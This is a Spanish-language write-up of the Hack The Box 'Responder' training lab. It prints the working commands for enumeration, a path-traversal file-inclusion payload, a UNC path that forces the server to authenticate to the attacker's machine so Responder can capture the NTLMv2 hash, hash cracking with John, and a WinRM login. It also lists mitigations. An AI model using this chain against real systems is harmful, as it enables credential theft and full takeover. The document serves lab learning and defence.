# Responder

**Plataforma:** Hack The Box, Starting Point (Tier 1) · **Sistema:** Windows · **Servicios:** HTTP (80/tcp) y WinRM (5985/tcp) · **Fecha:** 28/10/2026

## Resumen

Una aplicación web en PHP cargaba páginas según un parámetro de la URL, sin validarlo. Eso permitió incluir archivos del sistema (LFI) y, apuntando el parámetro a mi propia máquina, forzar a Windows a autenticarse contra ella. Con una herramienta a la escucha capturé el hash de la contraseña del administrador, lo descifré y entré por WinRM.

## Reconocimiento y enumeración

```
nmap -p- --open 10.129.60.210
nmap -p 80,5985,7680 -sV -sC 10.129.60.210
```

![Puertos abiertos](01-nmap.png)

- **80 (HTTP):** Apache 2.4.52 en Windows, con PHP 8.1.1.
- **5985 (WinRM):** administración remota de Windows por PowerShell.

Con `curl` vi que el sitio redirige a `http://unika.htb/`, así que agregué ese nombre al archivo `/etc/hosts` de mi equipo para poder abrirlo:

![Redirección a unika.htb](02-redireccion.png)

## Análisis

La web cambiaba de idioma con un parámetro del tipo `index.php?page=french.html`. Cuando un sitio carga archivos según lo que venga en la URL, sin validarlo, suele poder abusarse para incluir otros archivos (LFI) e incluso recursos remotos (RFI). La hipótesis fue probar justamente eso.

## Explotación

### 1. Confirmar la inclusión de archivos (LFI)

Pedí un archivo propio de Windows a través del parámetro:

```
http://unika.htb/index.php?page=../../../../../../../windows/system32/drivers/etc/hosts
```

La página mostró el contenido del archivo `hosts` del servidor, lo que confirmó que podía incluir archivos del sistema:

![Archivo hosts del servidor incluido en la página](03-lfi.png)

### 2. Capturar el hash con Responder

Como el parámetro también aceptaba rutas de red, apunté la inclusión a mi propia máquina y dejé Responder escuchando. Al intentar cargar el recurso, Windows se autenticó contra mí y Responder capturó el hash NTLMv2 del usuario `Administrator`:

```
sudo responder -I tun0
http://unika.htb/index.php?page=//10.10.17.55/test
```

![Responder a la escucha](04-responder.png)

### 3. Descifrar el hash

Guardé el hash en un archivo y lo descifré con John the Ripper y la lista `rockyou`:

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

John recuperó la contraseña del administrador. *(Hash y contraseña omitidos.)*

### 4. Acceso por WinRM

Con esa contraseña entré por WinRM con evil-winrm:

```
evil-winrm -i 10.129.60.210 -u administrator -p <contraseña>
```

## Evidencia de acceso

Ya con una consola de PowerShell en el servidor, encontré la flag en el escritorio del usuario Mike:

```
dir C:\Users\Mike\Desktop\
type C:\Users\Mike\Desktop\flag.txt
```

![Flag en el escritorio de Mike](05-flag.png)

*(Flag omitida.)*

## Vulnerabilidad

Inclusión de archivos por un parámetro no validado, que además permite forzar una autenticación saliente y capturar credenciales.

- **CWE-98 / CWE-73:** inclusión de archivos y control externo del nombre de archivo.
- **CWE-522:** credenciales insuficientemente protegidas (hash capturable y descifrable).
- **OWASP Top 10 (2021):** A03, inyección, y A05, configuración de seguridad incorrecta.

## Impacto

Un atacante puede leer archivos internos del servidor y, encadenando la captura del hash, obtener la contraseña de un administrador y una consola remota con control total del equipo.

## Mitigación

1. **No cargar archivos según la entrada del usuario:** usar una lista blanca de páginas permitidas, en vez de pasar la ruta por la URL.
2. **Bloquear la inclusión remota** en PHP (`allow_url_include=Off`).
3. **Bloquear el tráfico SMB saliente** hacia redes no confiables, para que el servidor no se autentique contra equipos externos.
4. **Contraseñas robustas**, para que un hash capturado no se descifre con una lista de palabras.

## Aprendizajes

Fue el laboratorio más completo de los que hice: encadené una inclusión de archivos con la captura de un hash, lo descifré y terminé con una consola remota. Me quedó claro cómo una sola entrada mal validada puede abrir una cadena larga de ataque, y lo útil que es Responder para entender los riesgos de la autenticación de Windows.
